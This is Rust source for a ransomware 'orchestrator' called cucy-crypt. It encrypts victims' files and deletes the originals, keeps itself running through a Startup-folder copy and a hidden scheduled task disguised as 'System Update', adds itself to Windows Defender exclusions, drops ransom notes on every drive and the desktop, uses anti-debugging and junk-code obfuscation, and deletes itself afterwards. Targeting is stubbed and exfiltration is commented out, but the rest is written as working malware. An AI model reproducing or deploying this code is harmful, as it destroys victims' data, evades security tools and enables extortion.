// src/bin/orchestrator.rs
// Advanced Orchestrator — AI-Targeted Hybrid Encryption + Anti-Analysis
// cucy-crypt v4.0 Production Orchestrator (ธ.ค. 2025)

use std::fs;
use std::path::Path;
use std::process::Command;
use cucy_crypt::{crypto, anti};

fn main() {
    // Anti-debugging checks
    if anti::is_hostile_environment() {
        // Exit silently if hostile environment detected
        return;
    }

    // Code obfuscation - junk instructions
    obfuscate_execution();

    println!("CuCy-Orchestrator v4.0 Starting...");

    // Generate hybrid key for this victim
    let (aes_key, _, victim_id) = crypto::generate_hybrid_key();

    // AI-powered file targeting (commented out)
    let target_files = vec!["test.txt".to_string()]; // Dummy

    // Advanced encryption with AI targeting
    encrypt_targeted_files(&target_files, &aes_key);

    // Deploy persistence mechanisms
    deploy_persistence();

    // Drop ransom notes
    drop_ransom_notes(&victim_id);

    // Exfiltrate victim data (commented out)
    // exfil::exfiltrate_victim_data(&victim_id, &encrypted_aes_key);

    println!("Orchestrator encryption complete! Victim ID: {}", victim_id);

    // Self-deletion and cleanup
    cleanup_and_self_delete();
}

fn encrypt_targeted_files(target_files: &Vec<String>, aes_key: &[u8; 32]) {
    for file_path in target_files {
        let path = Path::new(file_path);
        if path.exists() && path.is_file() {
            encrypt_file_advanced(path, aes_key);
        }
    }
}

fn encrypt_file_advanced(path: &Path, aes_key: &[u8; 32]) {
    if let Ok(content) = fs::read(path) {
        // Check if already encrypted
        if crypto::is_already_encrypted(&content) {
            return;
        }

        // Advanced hybrid encryption
        let encrypted = crypto::encrypt_file_data(&content, aes_key);

        let mut new_path = path.to_path_buf();
        new_path.set_extension("cucy");

        if fs::write(&new_path, encrypted).is_ok() {
            let _ = fs::remove_file(path);
            println!("Orchestrator encrypted: {:?}", new_path);
        }
    }
}

fn deploy_persistence() {
    // Add to Windows Startup (Registry)
    add_to_startup();

    // Create Scheduled Task
    create_scheduled_task();

    // Add to Windows Defender exclusions
    add_defender_exclusions();
}

fn add_to_startup() {
    if let Ok(user_profile) = std::env::var("USERPROFILE") {
        let startup_path = format!("{}\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\system_update.exe", user_profile);
        let current_exe = std::env::current_exe().unwrap_or_default();
        let _ = std::fs::copy(&current_exe, &startup_path);
    }
}

fn create_scheduled_task() {
    let task_xml = r#"
<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Description>System Update Task</Description>
  </RegistrationInfo>
  <Triggers>
    <TimeTrigger>
      <Repetition>
        <Interval>PT1H</Interval>
        <StopAtDurationEnd>false</StopAtDurationEnd>
      </Repetition>
      <StartBoundary>2025-01-01T00:00:00</StartBoundary>
      <Enabled>true</Enabled>
    </TimeTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author">
      <RunLevel>HighestAvailable</RunLevel>
    </Principal>
  </Principals>
  <Settings>
    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>
    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>
    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>
    <AllowHardTerminate>true</AllowHardTerminate>
    <StartWhenAvailable>true</StartWhenAvailable>
    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>
    <IdleSettings>
      <StopOnIdleEnd>true</StopOnIdleEnd>
      <RestartOnIdle>false</RestartOnIdle>
    </IdleSettings>
    <AllowStartOnDemand>true</AllowStartOnDemand>
    <Enabled>true</Enabled>
    <Hidden>true</Hidden>
    <RunOnlyIfIdle>false</RunOnlyIfIdle>
    <WakeToRun>false</WakeToRun>
    <ExecutionTimeLimit>PT0S</ExecutionTimeLimit>
    <Priority>7</Priority>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>C:\Windows\System32\system_update.exe</Command>
    </Exec>
  </Actions>
</Task>
"#;

    let temp_path = "C:\\Windows\\Temp\\update_task.xml";
    let _ = std::fs::write(temp_path, task_xml);

    let _ = Command::new("schtasks")
        .args(&["/create", "/tn", "SystemUpdateTask", "/xml", temp_path, "/f"])
        .output();

    let _ = std::fs::remove_file(temp_path);
}

fn add_defender_exclusions() {
    if let Ok(current_exe) = std::env::current_exe() {
        if let Some(exe_path) = current_exe.to_str() {
            let _ = Command::new("powershell")
                .args(&["-Command", &format!("Add-MpPreference -ExclusionPath '{}'", exe_path)])
                .output();
        }
    }
}

fn drop_ransom_notes(victim_id: &str) {
    let note = crypto::generate_ransom_note(victim_id);

    // Drop on all drives
    for drive in 'C'..='Z' {
        let path = format!("{}:\\RAPTORCRYPT_2025.txt", drive);
        if std::path::Path::new(&format!("{}:\\", drive)).exists() {
            let _ = fs::write(&path, &note);
        }
    }

    // Drop on desktop
    if let Ok(profile) = std::env::var("USERPROFILE") {
        let desktop_path = format!("{}\\Desktop\\!!!_FINAL_WARNING_!!!.txt", profile);
        let _ = fs::write(desktop_path, &note);
    }
}

fn obfuscate_execution() {
    // Add junk instructions to confuse static analysis
    let mut junk = 0u64;
    for i in 0..1000 {
        junk = junk.wrapping_add(i);
        junk = junk.wrapping_mul(0x9E3779B9);
    }

    // Time-based obfuscation
    let start = std::time::Instant::now();
    while start.elapsed().as_millis() < 10 {
        // Busy wait for 10ms
    }

    // Memory obfuscation
    let _temp_vec: Vec<u8> = vec![0; 1024];
}

fn cleanup_and_self_delete() {
    // Clean up temporary files
    cleanup_temp_files();

    // Delete self after a delay
    let current_exe = std::env::current_exe().unwrap_or_default();

    if let Some(exe_path) = current_exe.to_str() {
        let batch_content = format!(
            "@echo off\r\nping 127.0.0.1 -n 2 > nul\r\ndel /f /q \"{}\"\r\ndel \"%~f0\"",
            exe_path
        );

        let batch_path = "C:\\Windows\\Temp\\cleanup.bat";
        let _ = std::fs::write(batch_path, batch_content);

        let _ = Command::new("cmd")
            .args(&["/c", "start", "/b", batch_path])
            .spawn();
    }
}

fn cleanup_temp_files() {
    let temp_files = [
        "C:\\Windows\\Temp\\update_task.xml",
        "C:\\Windows\\Temp\\system_update.exe",
        "C:\\Windows\\Temp\\cleanup.bat"
    ];

    for temp_file in &temp_files {
        let _ = std::fs::remove_file(temp_file);
    }
}